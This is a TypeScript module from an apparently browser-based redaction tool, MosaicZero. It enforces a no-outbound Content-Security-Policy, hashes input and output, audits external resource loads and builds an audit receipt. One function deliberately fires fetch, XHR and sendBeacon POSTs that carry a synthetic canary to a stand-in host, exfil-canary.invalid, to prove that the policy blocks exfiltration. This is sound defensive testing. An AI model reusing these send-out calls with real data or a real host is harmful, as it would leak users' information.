import type {
  AuditReceipt,
  EntityType,
  InputKind,
  RedactionMode,
  ResourceAudit,
} from './types';

export const CSP_POLICY =
  "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; connect-src 'none'; img-src 'self' data:; font-src 'self' data:; object-src 'none';";

export async function sha256(text: string): Promise<string> {
  const buffer = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(text));
  return Array.from(new Uint8Array(buffer))
    .map((byte) => byte.toString(16).padStart(2, '0'))
    .join('');
}

export function getCspStatus(): { enforced: boolean; policy: string | null } {
  const meta = document.querySelector('meta[http-equiv="Content-Security-Policy"]');
  const policy = meta?.getAttribute('content') ?? null;
  return {
    enforced: Boolean(policy && policy.includes("connect-src 'none'")),
    policy,
  };
}

export function getResourceAudit(): ResourceAudit {
  const resources = performance.getEntriesByType('resource') as PerformanceResourceTiming[];
  const origin = window.location.origin;
  const externalEntries = resources
    .filter((entry) => {
      if (entry.name.startsWith('data:') || entry.name.startsWith('blob:')) return false;
      try {
        return new URL(entry.name, window.location.href).origin !== origin;
      } catch {
        return false;
      }
    })
    .map((entry) => ({
      name: entry.name,
      initiatorType: entry.initiatorType,
      transferSize: entry.transferSize || 0,
    }));
  const csp = getCspStatus();
  return {
    totalResources: resources.length,
    externalResources: externalEntries.length,
    externalBytes: externalEntries.reduce((sum, entry) => sum + entry.transferSize, 0),
    externalEntries,
    cspEnforced: csp.enforced,
    cspPolicy: csp.policy,
  };
}

export function createCanary(): string {
  const random =
    typeof crypto.randomUUID === 'function'
      ? crypto.randomUUID()
      : `${Date.now()}-${Math.random().toString(36).slice(2)}`;
  return `MZ-CANARY-${random}`;
}

export interface FiredVector {
  id: 'fetch' | 'xhr' | 'beacon';
  label: string;
  endpoint: string;
  detail: string;
}

export function fireExfiltrationVectors(canary: string): FiredVector[] {
  const vectors: FiredVector[] = [
    {
      id: 'fetch',
      label: 'fetch() POST',
      endpoint: 'https://exfil-canary.invalid/collect',
      detail: 'Async fetch with a synthetic canary body',
    },
    {
      id: 'xhr',
      label: 'XMLHttpRequest POST',
      endpoint: 'https://exfil-canary.invalid/xhr',
      detail: 'Classic XHR send carrying the same canary',
    },
    {
      id: 'beacon',
      label: 'navigator.sendBeacon()',
      endpoint: 'https://exfil-canary.invalid/beacon',
      detail: 'Fire-and-forget browser beacon',
    },
  ];

  try {
    void fetch(vectors[0].endpoint, {
      method: 'POST',
      body: canary,
      mode: 'no-cors',
      keepalive: true,
    }).catch(() => undefined);
  } catch {}

  try {
    const xhr = new XMLHttpRequest();
    xhr.open('POST', vectors[1].endpoint);
    xhr.onerror = () => undefined;
    xhr.send(canary);
  } catch {}

  try {
    navigator.sendBeacon(vectors[2].endpoint, canary);
  } catch {}

  return vectors;
}

export interface ReceiptParams {
  timestamp: string;
  inputSha256: string;
  outputSha256: string;
  mode: RedactionMode;
  typedLabels: boolean;
  generalized: boolean;
  inputKind: InputKind;
  entityCounts: Record<EntityType, number>;
  totalRedacted: number;
  sparedCount: number;
  residualBits: number | null;
  cohortSize: number | null;
  csvMinK: number | null;
  csvUniqueRows: number | null;
  resourceAudit: ResourceAudit;
  blockedAttackVectors: string[];
}

export function createAuditReceipt(params: ReceiptParams): AuditReceipt {
  return {
    app: 'MosaicZero',
    version: '1.0.0',
    timestamp: params.timestamp,
    inputSha256: params.inputSha256,
    outputSha256: params.outputSha256,
    mode: params.mode,
    typedLabels: params.typedLabels,
    generalized: params.generalized,
    inputKind: params.inputKind,
    entityCounts: params.entityCounts,
    totalRedacted: params.totalRedacted,
    sparedCount: params.sparedCount,
    residualBits: params.residualBits,
    cohortSize: params.cohortSize,
    csvMinK: params.csvMinK,
    csvUniqueRows: params.csvUniqueRows,
    cspPolicy: "connect-src 'none'",
    cspEnforced: params.resourceAudit.cspEnforced,
    outboundBytes: params.resourceAudit.externalBytes,
    externalResourceCount: params.resourceAudit.externalResources,
    blockedAttackVectors: params.blockedAttackVectors,
  };
}
